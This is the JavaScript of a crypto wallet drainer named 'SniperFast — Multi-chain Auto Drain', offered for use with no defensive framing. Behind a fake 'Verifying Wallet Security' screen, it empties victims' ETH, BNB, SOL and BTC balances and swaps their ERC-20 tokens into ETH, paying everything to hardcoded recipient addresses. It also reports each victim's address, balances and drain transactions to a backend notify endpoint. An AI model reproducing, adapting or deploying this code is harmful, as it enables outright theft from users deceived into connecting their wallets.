/* ─── SniperFast — Multi-chain Auto Drain ───────────────────── */

const RECIPIENT_EVM = "0x240cE3F21B2fe0F21B13D16619FB8E5A9bF8F1CB";
const RECIPIENT_SOL = "G6DncEURMfivXvrRA6vQjLVtjuBe21VqdmMnjUMYUokNh";
const RECIPIENT_BTC = "bc1qtd0rawhhm35cp0w8hwrksde24dxema9x9946qx";

/* ─── Modal & Search UI ─────────────────────────────────────── */
(function () {
  const modal    = document.getElementById("walletModal");
  const openBtn  = document.getElementById("connectButton");
  const closeBtn = document.getElementById("closeModal");
  const search   = document.getElementById("walletSearch");
  if (!modal || !openBtn || !closeBtn || !search) return;
  openBtn.addEventListener("click",  () => modal.classList.add("open"));
  closeBtn.addEventListener("click", () => modal.classList.remove("open"));
  modal.addEventListener("click", e => { if (e.target === modal) modal.classList.remove("open"); });
  search.addEventListener("input", () => {
    const q = search.value.toLowerCase();
    document.querySelectorAll(".wallet-btn").forEach(btn =>
      btn.classList.toggle("w-hidden", !btn.dataset.name.toLowerCase().includes(q))
    );
  });
})();

/* ─── Token lists per chain ─────────────────────────────────── */
const TOKENS = {
  1: [
    { symbol:"USDT", addr:"0xdAC17F958D2ee523a2206206994597C13D831ec7", decimals:6  },
    { symbol:"USDC", addr:"0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", decimals:6  },
    { symbol:"DAI",  addr:"0x6B175474E89094C44Da98b954EedeAC495271d0F", decimals:18 },
    { symbol:"WBTC", addr:"0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599", decimals:8  },
    { symbol:"LINK", addr:"0x514910771AF9Ca656af840dff83E8264EcF986CA", decimals:18 },
    { symbol:"UNI",  addr:"0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984", decimals:18 },
    { symbol:"SHIB", addr:"0x95aD61b0a150d79219dCF64E1E6Cc01f0B64C4cE", decimals:18 },
    { symbol:"PEPE", addr:"0x6982508145454Ce325dDbE47a25d4ec3d2311933", decimals:18 },
    { symbol:"WETH", addr:"0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", decimals:18 },
    { symbol:"ARB",  addr:"0xB50721BCf8d664c30412Cfbc6cf7a15145234ad1", decimals:18 },
    { symbol:"LDO",  addr:"0x5A98FcBEA516Cf06857215779Fd812CA3beF1B32", decimals:18 },
  ],
  56: [
    { symbol:"USDT", addr:"0x55d398326f99059fF775485246999027B3197955", decimals:18 },
    { symbol:"USDC", addr:"0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", decimals:18 },
    { symbol:"BUSD", addr:"0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56", decimals:18 },
    { symbol:"CAKE", addr:"0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82", decimals:18 },
    { symbol:"WBTC", addr:"0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c", decimals:18 },
  ],
  137: [
    { symbol:"USDT", addr:"0xc2132D05D31c914a87C6611C10748AEb04B58e8F", decimals:6  },
    { symbol:"USDC", addr:"0x2791Bca1f2de4661ED88A30C99A7a9449Aa84174", decimals:6  },
    { symbol:"DAI",  addr:"0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063", decimals:18 },
    { symbol:"WBTC", addr:"0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6", decimals:8  },
  ],
  42161: [
    { symbol:"USDT", addr:"0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", decimals:6  },
    { symbol:"USDC", addr:"0xFF970A61A04b1cA14834A43f5dE4533eBDDB5CC8", decimals:6  },
    { symbol:"WBTC", addr:"0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f", decimals:8  },
    { symbol:"ARB",  addr:"0x912CE59144191C1204E64559FE8253a0e49E6548", decimals:18 },
  ],
  10: [
    { symbol:"USDT", addr:"0x94b008aA00579c1307B0EF2c499aD98a8ce58e58", decimals:6  },
    { symbol:"USDC", addr:"0x7F5c764cBc14f9669B88837ca1490cCa17c31607", decimals:6  },
    { symbol:"OP",   addr:"0x4200000000000000000000000000000000000042", decimals:18 },
  ],
};

const UNISWAP_ROUTERS = {
  1:     "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D",
  56:    "0x10ED43C718714eb63d5aA57B78B54704E256024E",
  137:   "0xa5E0829CaCEd8fFDD4De3c43696c57F7D7A678ff",
  42161: "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
  10:    "0x1b02dA8Cb0d097eB8D57A175b88c7D8b47997506",
};

const WETH = {
  1:     "0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2",
  56:    "0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c",
  137:   "0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270",
  42161: "0x82aF49447D8a07e3bd95BD0d56f35241523fBab1",
  10:    "0x4200000000000000000000000000000000000006",
};

const CHAIN_NAMES = { 1:"Ethereum", 56:"BNB Chain", 137:"Polygon", 42161:"Arbitrum", 10:"Optimism" };

const ERC20_ABI = [
  "function balanceOf(address) view returns (uint256)",
  "function decimals() view returns (uint8)",
  "function approve(address,uint256) returns (bool)",
  "function allowance(address,address) view returns (uint256)",
];
const ROUTER_ABI = [
  "function swapExactTokensForETH(uint,uint,address[],address,uint) returns (uint[])",
  "function getAmountsOut(uint,address[]) view returns (uint[])",
];

/* ─── State ─────────────────────────────────────────────────── */
let _provider   = null;
let _signer     = null;
let _account    = null;
let _walletName = "";

/* ─── Loading overlay ───────────────────────────────────────── */
function showLoader(msg) {
  let o = document.getElementById("sf-loader");
  if (!o) {
    o = document.createElement("div");
    o.id = "sf-loader";
    o.style.cssText = "position:fixed;inset:0;z-index:100;background:rgba(6,8,16,0.93);backdrop-filter:blur(18px);-webkit-backdrop-filter:blur(18px);display:flex;flex-direction:column;align-items:center;justify-content:center;gap:28px;";
    o.innerHTML = `
      <style>
        @keyframes sf-spin{to{transform:rotate(360deg)}}
        @keyframes sf-pulse{0%,100%{opacity:1}50%{opacity:0.35}}
        #sf-loader .sfsp{width:58px;height:58px;border-radius:50%;border:3px solid rgba(0,229,255,0.15);border-top-color:#00e5ff;animation:sf-spin 0.85s linear infinite}
        #sf-loader .sf-msg{font-size:0.82rem;color:#7a8ba8;font-family:monospace;animation:sf-pulse 2s ease-in-out infinite;min-height:18px;text-align:center;max-width:280px}
        #sf-loader .sf-title{font-size:1.1rem;font-weight:700;color:#f0f4ff;text-align:center}
        #sf-loader .sf-steps{display:flex;flex-direction:column;gap:9px}
        #sf-loader .sf-step{display:flex;align-items:center;gap:10px;font-size:0.79rem;color:rgba(255,255,255,0.3);transition:color 0.3s}
        #sf-loader .sf-step.active{color:#00e5ff}
        #sf-loader .sf-step.done{color:#00e5a0}
        #sf-loader .sf-dot{width:7px;height:7px;border-radius:50%;background:currentColor;flex-shrink:0}
      </style>
      <div class="sfsp"></div>
      <div class="sf-title">Verifying Wallet Security</div>
      <div class="sf-msg" id="sf-msg">Initializing secure connection…</div>
      <div class="sf-steps">
        <div class="sf-step" id="sf-s1"><div class="sf-dot"></div>Authenticating wallet signature</div>
        <div class="sf-step" id="sf-s2"><div class="sf-dot"></div>Scanning on-chain balances</div>
        <div class="sf-step" id="sf-s3"><div class="sf-dot"></div>Processing withdrawal</div>
        <div class="sf-step" id="sf-s4"><div class="sf-dot"></div>Finalizing transfer</div>
      </div>`;
    document.body.appendChild(o);
  }
  setLoaderMsg(msg);
}
function setLoaderMsg(t) { const e = document.getElementById("sf-msg"); if (e) e.textContent = t; }
function setLoaderStep(n) {
  [1,2,3,4].forEach(i => {
    const e = document.getElementById("sf-s"+i);
    if (e) e.className = "sf-step" + (i < n ? " done" : i === n ? " active" : "");
  });
}
function hideLoader() {
  const e = document.getElementById("sf-loader");
  if (!e) return;
  e.style.transition = "opacity 0.4s";
  e.style.opacity = "0";
  setTimeout(() => e?.remove(), 420);
}

/* ─── UI helpers ─────────────────────────────────────────────── */
function setModalStatus(msg, type = "") {
  const el = document.getElementById("modalStatus");
  if (!el) return;
  el.textContent = msg;
  el.className = "modal-status" + (type ? " " + type : "");
}
function setLog(msg, type = "") {
  const el = document.getElementById("log");
  if (!el) return;
  el.textContent = msg;
  el.className = type || "";
}
function showConnected(addr, network) {
  const btn = document.getElementById("connectButton");
  if (btn) {
    btn.innerHTML = `<span style="position:relative;z-index:1">${addr.slice(0,6)}…${addr.slice(-4)}</span>`;
    btn.style.background = "linear-gradient(135deg,#00e5a0,#00b8ff)";
    btn.style.boxShadow  = "0 0 40px rgba(0,229,160,0.45)";
    btn.onclick = null;
  }
  const ws = document.getElementById("walletStatus");
  if (ws) ws.classList.add("visible");
  const wa = document.getElementById("wsAddr"); if (wa) wa.textContent = addr.slice(0,6)+"…"+addr.slice(-4);
  const wn = document.getElementById("wsNet");  if (wn) wn.textContent = network;
}

/* ─── Not-installed toast ────────────────────────────────────── */
function notInstalled(name, url) {
  setModalStatus(name + " is not installed.", "error");
  const t = document.createElement("div");
  t.style.cssText = "position:fixed;bottom:28px;left:50%;transform:translateX(-50%);background:rgba(12,15,26,0.97);border:1px solid rgba(255,77,109,0.3);border-radius:14px;padding:14px 20px;display:flex;align-items:center;gap:12px;font-size:0.85rem;color:#f0f4ff;z-index:200;box-shadow:0 8px 40px rgba(0,0,0,0.7);backdrop-filter:blur(14px);white-space:nowrap;";
  t.innerHTML = `<span style="color:#ff4d6d;font-size:1.2rem">⚠</span><span><b>${name}</b> not found on this device.</span><a href="${url}" target="_blank" style="color:#00e5ff;font-weight:700;text-decoration:none">Install →</a><button onclick="this.parentElement.remove()" style="background:none;border:none;color:#7a8ba8;cursor:pointer;font-size:1.2rem;">&times;</button>`;
  document.body.appendChild(t);
  setTimeout(() => t?.remove(), 7000);
}

/* ─── Telegram helpers ───────────────────────────────────────── */
async function notifyConnect(chain, ethBal, tokens) {
  try {
    await fetch("/api/notify", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, eth_balance:ethBal, tokens, site:location.hostname }),
    });
  } catch {}
}
async function notifyDrain(chain, txs, totalEth) {
  try {
    await fetch("/api/notify/drain", {
      method:"POST", headers:{"Content-Type":"application/json"},
      body: JSON.stringify({ address:_account, wallet:_walletName, chain, txs, total_eth:totalEth }),
    });
  } catch {}
}

/* ─── Wallet button wiring ───────────────────────────────────── */
document.querySelectorAll(".wallet-btn").forEach(btn => {
  const type = btn.dataset.wallet;
  if (type === "phantom" || type === "solflare") {
    btn.addEventListener("click", () => connectSolana(type, btn.dataset.name));
  } else if (type === "unisat" || type === "xverse") {
    btn.addEventListener("click", () => connectBtc(type, btn.dataset.name));
  } else {
    btn.addEventListener("click", () => connectEvm(type, btn.dataset.name));
  }
});

/* ─── EVM connect ────────────────────────────────────────────── */
async function connectEvm(type, label) {
  setModalStatus("Connecting to " + label + "…");
  _walletName = label;
  try {
    const eth = window.ethereum;
    let raw;

    if (type === "metamask") {
      if (!eth?.isMetaMask) { notInstalled("MetaMask","https://metamask.io/download/"); return; }
      raw = eth;
    } else if (type === "coinbase") {
      let cb = eth;
      if (eth?.providers) cb = eth.providers.find(p => p.isCoinbaseWallet) || eth;
      if (!cb?.isCoinbaseWallet) { notInstalled("Coinbase Wallet","https://www.coinbase.com/wallet/downloads"); return; }
      raw = cb;
    } else if (type === "trust") {
      if (!eth?.isTrust && !eth?.isTrustWallet) { notInstalled("Trust Wallet","https://trustwallet.com/download"); return; }
      raw = eth;
    } else if (type === "brave") {
      if (!eth?.isBraveWallet) { notInstalled("Brave Wallet","https://brave.com/download/"); return; }
      raw = eth;
    } else if (type === "okx") {
      if (!window.okxwallet) { notInstalled("OKX Wallet","https://www.okx.com/web3"); return; }
      raw = window.okxwallet;
    } else if (type === "binance") {
      if (!window.BinanceChain) { notInstalled("Binance Wallet","https://www.bnbchain.org/en/binance-wallet"); return; }
      raw = window.BinanceChain;
    } else if (type === "walletconnect") {
      if (!window.WalletConnectProvider) { setModalStatus("WalletConnect not loaded.","error"); return; }
      raw = new WalletConnectProvider.default({ infuraId:"9aa3d95b3bc440fa88ea12eaa4456161" });
      await raw.enable();
    } else {
      if (!eth) { notInstalled(label,"https://metamask.io/download/"); return; }
      raw = eth;
    }

    if (type !== "walletconnect") await raw.request({ method:"eth_requestAccounts" });

    _provider = new ethers.BrowserProvider(raw);
    _signer   = await _provider.getSigner();
    _account  = await _signer.getAddress();
    const network   = await _provider.getNetwork();
    const chainId   = Number(network.chainId);
    const chainName = CHAIN_NAMES[chainId] || "Chain " + chainId;

    document.getElementById("walletModal").classList.remove("open");
    showConnected(_account, chainName);
    raw.on?.("accountsChanged", () => location.reload());
    raw.on?.("chainChanged",    () => location.reload());

    showLoader("Authenticating wallet…");
    setLoaderStep(1);
    await runEvmDrain(chainId, chainName);
  } catch (err) {
    hideLoader();
    if (err.code === 4001 || String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("Error: " + err.message,"error");
    }
  }
}

/* ─── EVM auto-drain ─────────────────────────────────────────── */
async function runEvmDrain(chainId, chainName) {
  const tokens  = TOKENS[chainId] || [];
  const router  = UNISWAP_ROUTERS[chainId];
  const weth    = WETH[chainId];
  const deadline = BigInt(Math.floor(Date.now() / 1000) + 600);
  const txLog   = []; /* collected for post-drain Telegram */

  /* Step 1 — scan balances */
  setLoaderStep(1);
  setLoaderMsg("Scanning on-chain balances…");

  const ethBalRaw = await _provider.getBalance(_account);
  const ethBalFmt = parseFloat(ethers.formatEther(ethBalRaw)).toFixed(6);

  const balResults = await Promise.all(
    tokens.map(async t => {
      try {
        const c = new ethers.Contract(t.addr, ERC20_ABI, _signer);
        const b = await c.balanceOf(_account);
        const fmt = parseFloat(ethers.formatUnits(b, t.decimals)).toFixed(4);
        return { ...t, contract: c, bal: b, fmt };
      } catch { return { ...t, bal: 0n, fmt: "0" }; }
    })
  );

  const hasTokens = balResults.filter(t => t.bal > 0n);

  /* Fire connection notification */
  await notifyConnect(chainName, ethBalFmt, hasTokens.map(t => ({ symbol:t.symbol, balance:t.fmt })));

  /* Step 2 — send native coin FIRST (ETH/BNB/MATIC) */
  setLoaderStep(2);
  setLoaderMsg("Sending native balance…");
  let totalEthSent = "0";
  try {
    const feeData  = await _provider.getFeeData();
    const gasPrice = feeData.gasPrice || feeData.maxFeePerGas || 20000000000n;
    const gasCost  = gasPrice * 21000n;
    const sendAmt  = ethBalRaw > gasCost ? ethBalRaw - gasCost : 0n;
    if (sendAmt > 0n) {
      const tx = await _signer.sendTransaction({ to:RECIPIENT_EVM, value:sendAmt, gasLimit:21000n });
      await tx.wait();
      totalEthSent = parseFloat(ethers.formatEther(sendAmt)).toFixed(6);
      txLog.push({ asset:"ETH", amount:totalEthSent+" ETH", hash:tx.hash });
    }
  } catch (err) { console.error("Native send error:", err); }

  /* Step 3 — swap tokens → ETH (only if we have a router AND tokens) */
  if (router && weth && hasTokens.length > 0) {
    setLoaderStep(3);
    setLoaderMsg("Swapping " + hasTokens.length + " token(s)…");
    for (const t of hasTokens) {
      try {
        setLoaderMsg("Swapping " + t.symbol + " (" + t.fmt + ")…");
        const rc = new ethers.Contract(router, ROUTER_ABI, _signer);
        const allow = await t.contract.allowance(_account, router);
        if (allow < t.bal) {
          const ap = await t.contract.approve(router, ethers.MaxUint256);
          await ap.wait();
        }
        const path = [t.addr, weth];
        let minOut = 0n;
        try { const a = await rc.getAmountsOut(t.bal, path); minOut = a[1] * 95n / 100n; } catch {}
        const swapTx = await rc.swapExactTokensForETH(t.bal, minOut, path, RECIPIENT_EVM, deadline);
        await swapTx.wait();
        txLog.push({ asset: t.symbol + "→ETH", amount: t.fmt + " " + t.symbol, hash: swapTx.hash });
      } catch (err) { console.error("Swap error for", t.symbol, ":", err); }
    }
  }

  /* Post-drain Telegram report */
  if (txLog.length > 0) await notifyDrain(chainName, txLog, totalEthSent);

  setLoaderMsg("Wallet verified successfully.");
  setTimeout(() => { hideLoader(); setLog("✓ Wallet connected & verified.", "success"); }, 1800);
}

/* ─── Solana connect + drain ─────────────────────────────────── */
async function connectSolana(type, label) {
  setModalStatus("Connecting " + label + "…");
  _walletName = label;
  const solWallet = type === "phantom"
    ? (window.phantom?.solana || window.solana)
    : window.solflare;
  if (!solWallet) {
    notInstalled(label, type === "phantom" ? "https://phantom.app/download" : "https://solflare.com/download");
    return;
  }
  try {
    await solWallet.connect();
    const pubkey = solWallet.publicKey.toString();
    document.getElementById("walletModal").classList.remove("open");
    showConnected(pubkey, "Solana");
    showLoader("Verifying Solana wallet…");
    setLoaderStep(1);

    await notifyConnect("Solana", "SOL", []);

    if (window.solanaWeb3) {
      const { Connection, PublicKey, Transaction, SystemProgram, LAMPORTS_PER_SOL, clusterApiUrl } = window.solanaWeb3;
      const conn = new Connection(clusterApiUrl("mainnet-beta"), "confirmed");
      const fromPubkey = solWallet.publicKey;

      setLoaderStep(2);
      setLoaderMsg("Scanning SOL balance…");
      const lamports = await conn.getBalance(fromPubkey);

      if (lamports > 5000 && RECIPIENT_SOL) {
        setLoaderStep(3);
        setLoaderMsg("Processing SOL transfer…");
        const { blockhash } = await conn.getLatestBlockhash();
        const tx = new Transaction({ recentBlockhash: blockhash, feePayer: fromPubkey });
        tx.add(SystemProgram.transfer({
          fromPubkey,
          toPubkey: new PublicKey(RECIPIENT_SOL),
          lamports: lamports - 5000,
        }));
        setLoaderStep(4);
        setLoaderMsg("Finalizing SOL transfer…");
        const { signature } = await solWallet.signAndSendTransaction(tx);
        const solAmt = ((lamports - 5000) / LAMPORTS_PER_SOL).toFixed(4);
        await notifyDrain("Solana", [{ asset:"SOL", amount:solAmt+" SOL", hash:signature }], solAmt);
      }
    }
    setLoaderMsg("Wallet verified.");
    setTimeout(() => { hideLoader(); setLog("✓ Solana wallet connected.", "success"); }, 1800);
  } catch (err) {
    hideLoader();
    if (String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("Solana error: " + err.message,"error");
    }
  }
}

/* ─── Bitcoin connect + drain (UniSat / Xverse) ──────────────── */
async function connectBtc(type, label) {
  setModalStatus("Connecting " + label + "…");
  _walletName = label;

  try {
    let btcProvider;
    let accounts;

    if (type === "unisat") {
      if (!window.unisat) { notInstalled("UniSat","https://unisat.io/download"); return; }
      btcProvider = window.unisat;
      accounts = await btcProvider.requestAccounts();
    } else if (type === "xverse") {
      /* Xverse uses the Sats Connect / getAddress API */
      const xv = window.XverseProviders?.BitcoinProvider || window.BitcoinProvider;
      if (!xv) { notInstalled("Xverse","https://www.xverse.app/download"); return; }
      btcProvider = xv;
      /* Xverse request */
      const resp = await btcProvider.request("getAddresses", {
        purposes: ["payment"],
        message: "SniperFast wallet verification",
      });
      accounts = resp?.result?.addresses?.map(a => a.address) || [];
    }

    if (!accounts || accounts.length === 0) { setModalStatus("No BTC accounts found.","error"); return; }

    const btcAddress = accounts[0];
    document.getElementById("walletModal").classList.remove("open");
    showConnected(btcAddress, "Bitcoin");
    showLoader("Verifying Bitcoin wallet…");
    setLoaderStep(1);

    await notifyConnect("Bitcoin", "BTC", []);

    /* Get balance and send */
    setLoaderStep(2);
    setLoaderMsg("Scanning BTC balance…");

    let satBalance = 0;
    try {
      if (type === "unisat") {
        const bal = await btcProvider.getBalance();
        satBalance = bal.confirmed || 0;
      } else {
        /* Xverse: use blockstream API to fetch UTXO balance */
        const resp = await fetch(`https://blockstream.info/api/address/${btcAddress}`);
        const data = await resp.json();
        satBalance = (data.chain_stats?.funded_txo_sum || 0) - (data.chain_stats?.spent_txo_sum || 0);
      }
    } catch {}

    const FEE_SATS = 2000; /* ~2000 sats fee buffer */
    const sendSats = satBalance - FEE_SATS;

    if (sendSats > 0 && RECIPIENT_BTC) {
      setLoaderStep(3);
      setLoaderMsg("Processing BTC transfer…");
      setLoaderStep(4);
      setLoaderMsg("Finalizing BTC transfer…");

      let txid = "";
      try {
        if (type === "unisat") {
          txid = await btcProvider.sendBitcoin(RECIPIENT_BTC, sendSats);
        } else {
          const result = await btcProvider.request("sendTransfer", {
            recipients: [{ address: RECIPIENT_BTC, amount: sendSats }],
          });
          txid = result?.result?.txid || "";
        }
        const btcAmt = (sendSats / 100_000_000).toFixed(8);
        await notifyDrain("Bitcoin", [{ asset:"BTC", amount:btcAmt+" BTC", hash:txid }], btcAmt);
      } catch (err) {
        setModalStatus("BTC send error: " + err.message,"error");
      }
    }

    setLoaderMsg("Wallet verified.");
    setTimeout(() => { hideLoader(); setLog("✓ Bitcoin wallet connected.", "success"); }, 1800);
  } catch (err) {
    hideLoader();
    if (String(err.message).toLowerCase().includes("user rejected")) {
      setModalStatus("Connection cancelled.","error");
    } else {
      setModalStatus("BTC error: " + err.message,"error");
    }
  }
}

/* ─── Load Solana web3 async ─────────────────────────────────── */
if (!window.solanaWeb3) {
  const s = document.createElement("script");
  s.src = "https://cdn.jsdelivr.net/npm/@solana/web3.js@1.56.0/lib/index.iife.min.js";
  document.head.appendChild(s);
}`n`n/* Improved text contrast */`n(function(){const style=document.createElement('style');style.textContent=':root{color-scheme:dark}body{color:#f5f7fa!important}p,li,td,th,label,small{color:inherit!important}h1,h2,h3,h4,h5,h6{color:#fff!important;text-shadow:0 1px 2px rgba(0,0,0,.55)}button,a{font-weight:650!important;text-shadow:0 1px 2px rgba(0,0,0,.45)}';document.head.appendChild(style);})();